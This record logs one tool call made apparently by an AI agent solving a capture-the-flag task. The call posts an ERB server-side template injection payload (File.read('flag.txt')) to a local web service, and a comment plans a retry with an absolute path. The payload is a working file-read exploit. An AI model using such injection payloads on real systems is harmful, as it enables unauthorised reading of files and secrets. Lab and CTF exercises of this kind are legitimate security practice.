# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 响应回显flag原文; 失败则换绝对路径/app/flag.txt重试","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"number=1\u0026sentence=%3C%25%3D%20File.read(%27flag.txt%27)%20%25%3E","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:4567/generate"},"identifier":"read_flag_via_erb","next_movements":[{"id":"locate_flag_via_erb","op":"doing"}],"server_name":""}
```

